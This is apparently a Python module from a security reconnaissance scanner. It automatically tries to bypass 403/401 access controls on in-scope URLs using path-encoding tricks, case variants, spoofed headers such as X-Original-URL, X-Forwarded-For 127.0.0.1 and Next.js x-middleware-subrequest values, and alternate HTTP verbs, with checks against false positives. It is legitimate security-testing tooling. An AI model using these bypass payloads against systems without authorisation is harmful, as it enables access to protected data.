
import re
import threading
from itertools import zip_longest
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse
from core.normalizer import safe_urlparse, safe_host

from core import cf_gate
from core.http_client import get_text, get_response
from core.i18n import t
from core.version import VERSION
from core.runner import skip_requested, reset_skip
from modules.active.exposure import CHECKS as _EXPOSURE_CHECKS, _is_html

_PATH_TRICKS = [

    "{p}/",
    "{p}/.",
    "{p}//",
    "//{p}",
    "{p}/./",
    "{p}/../{last}",
    "{p}%2e",
    "{p}%2f",
    "{p}%2f%2f",
    "{p}%00",
    "{p}/%2e/",
    "{p}..;/",
    "{p};/",
    "{p};swagger-ui",
    "{p};random=x",
    "{p}%20",
    "{p}%09",
    "{p}?",
    "{p}.json",
    "{p}.html",
    "{p}.xml",
    "{p}~",

    "{p}%2500",
    "{p}%252f",
    "{p}%25%32%66",
    "{p}%2e%2e%2f{last}",
    "{p}/%20",
    "{p}%c0%af",
    "{p}%uff0f",
    "{p}%0a",
    "{p}%0d",
    "{p}%0d%0a",
    "{p}?.json",
    "{p}?.css",
    "{p}?a=b",
    "//{p}//",
    "/./{p}",
    "/.;/{p}",
    "..%2f{p}",
    "{p}\\..",
    "{p}%5c..",
    "%23{p}",
    "{p}.",
    "{p}%",
    "{p}...",
    "{p}%252e",

    "{p}/..%3b/",
    "{p}%0b",
    "{p}%0c",
    "{p}/*",
]

_VERB_TRICKS_SAFE = ["OPTIONS", "HEAD", "PROPFIND", "TRACE"]
_VERB_TRICKS = _VERB_TRICKS_SAFE

def _case_variants(path):
    if not path or path == "/":
        return []
    parts = path.rsplit("/", 1)
    if len(parts) != 2 or not parts[1]:
        return []
    prefix, last = parts

    stem = last.split(".", 1)[0]
    if not stem or not stem.isascii() or not any(c.isalpha() for c in stem):
        return []
    ext = last[len(stem):]
    variants = set()
    if stem != stem.upper():
        variants.add(prefix + "/" + stem.upper() + ext)
    if stem != stem.capitalize():
        variants.add(prefix + "/" + stem.capitalize() + ext)

    if len(stem) >= 2 and stem[1] != stem[1].upper():
        variants.add(prefix + "/" + stem[0] + stem[1].upper() + stem[2:] + ext)
    return [v for v in variants if v != path]

def _header_tricks(path, base):
    return [

        {"X-Original-URL": path},
        {"X-Rewrite-URL": path},

        {"X-Original-Uri": path},
        {"X-Rewrite-Path": path},
        {"X-Envoy-Original-Path": path},
        {"X-HTTP-Method-Override": "GET"},
        {"X-Override-Url": path},

        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Forwarded-Host": "127.0.0.1"},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
        {"X-Originating-IP": "127.0.0.1"},
        {"X-Remote-IP": "127.0.0.1"},
        {"X-Client-IP": "127.0.0.1"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Forwarded-Server": "127.0.0.1"},
        {"X-Backend-Server": "127.0.0.1"},

        {"CF-Connecting-IP": "127.0.0.1"},
        {"True-Client-IP": "127.0.0.1"},
        {"Fastly-Client-Ip": "127.0.0.1"},

        {"Referer": base},
        {"Referer": base + path},

        {"X-Forwarded-For": "127.0.0.1, evil.com"},

        {"x-original-url": path},
        {"X-ORIGINAL-URL": path},

        {"Referrer": base},
        {"Base-Url": base},

        {"X-Forwarded-Scheme": "http"},
        {"X-Forwarded-Proto": "http"},
        {"X-Forwarded-Port": "80"},
        {"X-ProxyUser-Ip": "127.0.0.1"},
        {"X-Forwarded-For": "localhost"},
        {"Forwarded": "for=127.0.0.1;host=127.0.0.1;proto=http"},

        {"x-middleware-subrequest": "middleware"},
        {"x-middleware-subrequest": "src/middleware"},
        {"x-middleware-subrequest": "pages/_middleware"},
        {"x-middleware-subrequest": "middleware:middleware:middleware:middleware:middleware"},
        {"x-middleware-subrequest": "src/middleware:src/middleware:src/middleware:src/middleware:src/middleware"},

        {"X-Forwarded-Prefix": path},
        {"X-Forwarded-Path": path},
    ]

_MAX_TARGETS = 40
_RAND = "zq7bypass404chk"

def _sig_for_path(path):
    pl = path.lower().split("?")[0].split("#")[0]
    if not pl.startswith("/"):
        pl = "/" + pl
    for cid, cpath, sig in _EXPOSURE_CHECKS:
        if pl.endswith(cpath.lower()):
            return (cid, sig)
    return None

def _content_confirms(body, sig):
    if not body or not body.strip():
        return False
    if _is_html(body):
        return False
    if sig is None:

        return True
    return bool(sig.search(body[:5000]))

def _raw_fetch(scheme, host, port, raw_path, timeout=8, headers=None):
    if not raw_path.startswith("/"):
        raw_path = "/" + raw_path
    _hostport = host if port in (80, 443, None) else f"{host}:{port}"
    url = f"{scheme}://{_hostport}{raw_path}"

    try:
        from core.http_client import has_curl_cffi, is_insecure
        import core.http_client as _hc
        if has_curl_cffi():
            from curl_cffi import requests as _cc, CurlOpt
            _sess = _cc.Session()
            try:
                _sess.curl.setopt(CurlOpt.PATH_AS_IS, 1)
                _imp = getattr(_hc, "_IMPERSONATE", None) or "chrome"
                h = {"Accept": "*/*"}
                if headers:
                    h.update(headers)
                h = cf_gate.merge(h, host)
                r = _sess.get(url, headers=h, timeout=timeout, allow_redirects=False,
                              verify=not is_insecure(), impersonate=_imp)
                return (r.status_code, (r.text or "")[:8192])
            finally:
                try:
                    _sess.close()
                except Exception:
                    pass
    except Exception:
        pass

    import http.client as _hcl
    from core.ssl_context import make_ssl_context as _mkctx
    conn = None
    try:
        if scheme == "https":
            conn = _hcl.HTTPSConnection(host, port or 443, timeout=timeout, context=_mkctx())
        else:
            conn = _hcl.HTTPConnection(host, port or 80, timeout=timeout)
        h = {"User-Agent": f"Mozilla/5.0 (X11; Linux x86_64) ReconCEPTOR/{VERSION}", "Accept": "*/*"}
        if headers:
            h.update(headers)
        conn.request("GET", raw_path, headers=cf_gate.merge(h, host))
        resp = conn.getresponse()
        return (resp.status, resp.read(8192).decode("utf-8", "replace"))
    except Exception:
        return None
    finally:
        if conn is not None:
            try:
                conn.close()
            except Exception:
                pass

def _try_bypass(base_url, path, sig, timeout=8):

    generic_mode = sig is None
    orig_403_body = ""
    if generic_mode:
        _resp = get_response(base_url, timeout=timeout, retries=1, follow_redirects=True)
        if _resp and _resp.get("body"):
            orig_403_body = _resp["body"][:2000]

    _pr = safe_urlparse(base_url)
    _scheme = _pr.scheme or "https"
    _host = safe_host(base_url)
    try:
        _port = _pr.port or (443 if _scheme == "https" else 80)
    except ValueError:
        return None

    host_root = f"{_scheme}://{_pr.netloc}"
    p = path if path.startswith("/") else "/" + path

    last_seg = p.rsplit("/", 1)[-1] if "/" in p else p

    p_rnd_prefix = p.rsplit("/", 1)[0] + "/" + _RAND

    for tmpl in _PATH_TRICKS:
        if skip_requested():
            return None
        try:
            variant = tmpl.replace("{p}", p).replace("{last}", last_seg)
            res = _raw_fetch(_scheme, _host, _port, variant, timeout=timeout)
            if not res:
                continue
            st, body = res
            if not (200 <= st < 300) or not _content_confirms(body, sig):
                continue

            rnd = tmpl.replace("{p}", p_rnd_prefix).replace("{last}", _RAND)
            rres = _raw_fetch(_scheme, _host, _port, rnd, timeout=timeout)
            if rres and 200 <= rres[0] < 300 and _content_confirms(rres[1], sig):
                continue

            if generic_mode and orig_403_body and body[:2000].strip() == orig_403_body.strip():
                continue

            _disp = host_root + (variant if variant.startswith("/") else "/" + variant)
            return (f"path:{tmpl.replace('{p}','PATH').replace('{last}','LAST')}", _disp)
        except Exception:
            continue

    for case_variant in _case_variants(p):
        if skip_requested():
            return None
        try:
            url = host_root + case_variant
            body = get_text(url, timeout=timeout, retries=1)
            if not body or not _content_confirms(body, sig):
                continue

            rnd_parts = case_variant.rsplit("/", 1)
            rnd_variant = rnd_parts[0] + "/" + _RAND if len(rnd_parts) == 2 else case_variant
            rbody = get_text(host_root + rnd_variant, timeout=timeout, retries=1)
            if rbody and _content_confirms(rbody, sig):
                continue
            return (f"case:{case_variant.rsplit('/',1)[-1]}", url)

        except Exception:
            continue

    for hdr in _header_tricks(p, host_root):
        if skip_requested():
            return None
        try:
            body = get_text(base_url, timeout=timeout, retries=1, headers=hdr)
            if not body or not _content_confirms(body, sig):
                continue

            hdr_rnd = dict(hdr)
            for k in hdr_rnd:
                if hdr_rnd[k] == p:
                    hdr_rnd[k] = p.rsplit("/", 1)[0] + "/" + _RAND
            rbody = get_text(host_root + p.rsplit("/", 1)[0] + "/" + _RAND,
                             timeout=timeout, retries=1, headers=hdr_rnd)
            if rbody and _content_confirms(rbody, sig):
                continue
            return (f"header:{list(hdr.keys())[0]}", base_url)
        except Exception:
            continue

    import urllib.request as _ureq
    import urllib.error as _uerr
    from core.ssl_context import make_ssl_context as _make_ssl
    _verb_ua = f"Mozilla/5.0 (compatible; ReconCEPTOR/{VERSION})"
    _ctx = _make_ssl()

    class _NoRedir(_ureq.HTTPRedirectHandler):
        def redirect_request(self, req, fp, code, msg, headers, newurl):
            return None
    _opener = _ureq.build_opener(_NoRedir, _ureq.HTTPSHandler(context=_ctx))

    for verb in _VERB_TRICKS_SAFE:
        if skip_requested():
            return None
        try:
            req = _ureq.Request(base_url, method=verb, headers={"User-Agent": _verb_ua})
            with _opener.open(req, timeout=timeout) as r:
                st = r.status
                body = ""
                try:
                    body = r.read(65536).decode("utf-8", errors="replace")
                except Exception:
                    pass
        except _uerr.HTTPError as e:
            st = e.code
            body = ""
            try:
                body = e.read(4096).decode("utf-8", errors="replace")
            except Exception:
                pass
        except Exception:
            continue

        if st >= 400:
            continue

        if verb == "HEAD" and st == 200:
            try:
                rreq = _ureq.Request(host_root + p_rnd_prefix, method=verb, headers={"User-Agent": _verb_ua})
                with _opener.open(rreq, timeout=timeout) as rr:
                    rnd_st = rr.status
                if rnd_st == st:
                    continue
                return (f"verb:{verb} → {st}", base_url)
            except _uerr.HTTPError as e:
                if e.code != st:
                    return (f"verb:{verb} → {st}", base_url)
                continue
            except Exception:
                continue

        if verb == "OPTIONS" and sig is None:
            continue
        if body and _content_confirms(body, sig):
            try:
                rreq = _ureq.Request(host_root + p_rnd_prefix, method=verb, headers={"User-Agent": _verb_ua})
                with _opener.open(rreq, timeout=timeout) as rr:
                    rbody = rr.read(4096).decode("utf-8", errors="replace")
            except Exception:
                rbody = ""
            if rbody and _content_confirms(rbody, sig):
                continue
            return (f"verb:{verb} → body-match", base_url)

    return None

def _collect_targets(datastore, domain, threads):
    """Refused addresses: endpoints of the JS, content discovery, sensitive files. The three kinds and the hosts take
    turns, so that one host that refuses everything does not use up the whole list."""
    from core.normalizer import plain_http_hosts
    from core.url_constructor import hands_off, options_only
    _http_hosts = plain_http_hosts(datastore)
    seen_url = set()
    live, found, files = {}, {}, {}

    def _add(kind, path, url, allow_no_sig=False):
        _h = (safe_urlparse(url).hostname or "").lower()
        if url in seen_url or not _h or not datastore._host_in_scope(_h):
            return
        sp = _sig_for_path(path)
        if not sp and not allow_no_sig:
            return
        seen_url.add(url)
        kind.setdefault(_h, []).append((url, path, sp[1] if sp else None))

    for v in datastore.get_values("meta"):
        if v.startswith("discovery="):
            parts = v[len("discovery="):].split("|")
            if len(parts) >= 3 and parts[2] in ("403", "401"):
                _add(found, parts[0], parts[1])
        elif v.startswith("blocked403="):
            parts = v[len("blocked403="):].split("|", 1)
            if len(parts) == 2:
                _add(files, parts[0], parts[1])
        elif v.startswith("js_live="):
            parts = v[len("js_live="):].split("|", 3)
            if len(parts) < 3 or parts[1] not in ("403", "401"):
                continue
            host, ep = parts[0], parts[2]
            if host and ep.startswith("/") and not options_only(ep) and not hands_off(ep):
                _add(live, ep, f"{'http' if host in _http_hosts else 'https'}://{host}{ep}", allow_no_sig=True)

    def _turns(by_host):
        for row in zip_longest(*by_host.values()):
            yield from (x for x in row if x)

    kinds = zip_longest(_turns(live), _turns(found), _turns(files))
    return [x for row in kinds for x in row if x][:_MAX_TARGETS]

def check_bypass(datastore, progress, threads=20, domain=""):
    reset_skip()
    try:
        progress.section(t("403 Bypass", "403 Bypass"))
    except Exception:
        pass

    targets = _collect_targets(datastore, domain, threads)

    if not targets:
        try:
            progress.finish("bypass", "skipped",
                            t("imzali 403 hedefi yok", "no signature 403 targets"))
        except Exception:
            pass
        return {"found": 0, "items": []}

    found = []
    lock = threading.Lock()

    def _work(item):
        url, path, sig = item
        if skip_requested():
            return
        res = _try_bypass(url, path, sig)
        if res:
            technique, evidence = res
            with lock:
                found.append((technique, evidence))
                try:
                    datastore.add("meta", f"bypass={technique}|{evidence}", "bypass")
                except Exception:
                    pass

    with ThreadPoolExecutor(max_workers=max(2, min(threads, len(targets)))) as pool:
        futs = [pool.submit(_work, it) for it in targets]
        for f in as_completed(futs):
            if skip_requested():
                for x in futs:
                    x.cancel()
                break

    try:
        progress.finish("bypass", "ok" if found else "empty",
                        t(f"{len(targets)} hedef → {len(found)} DOGRULANMIS bypass",
                          f"{len(targets)} targets → {len(found)} CONFIRMED bypass"))
    except Exception:
        pass
    return {"found": len(found), "items": found}
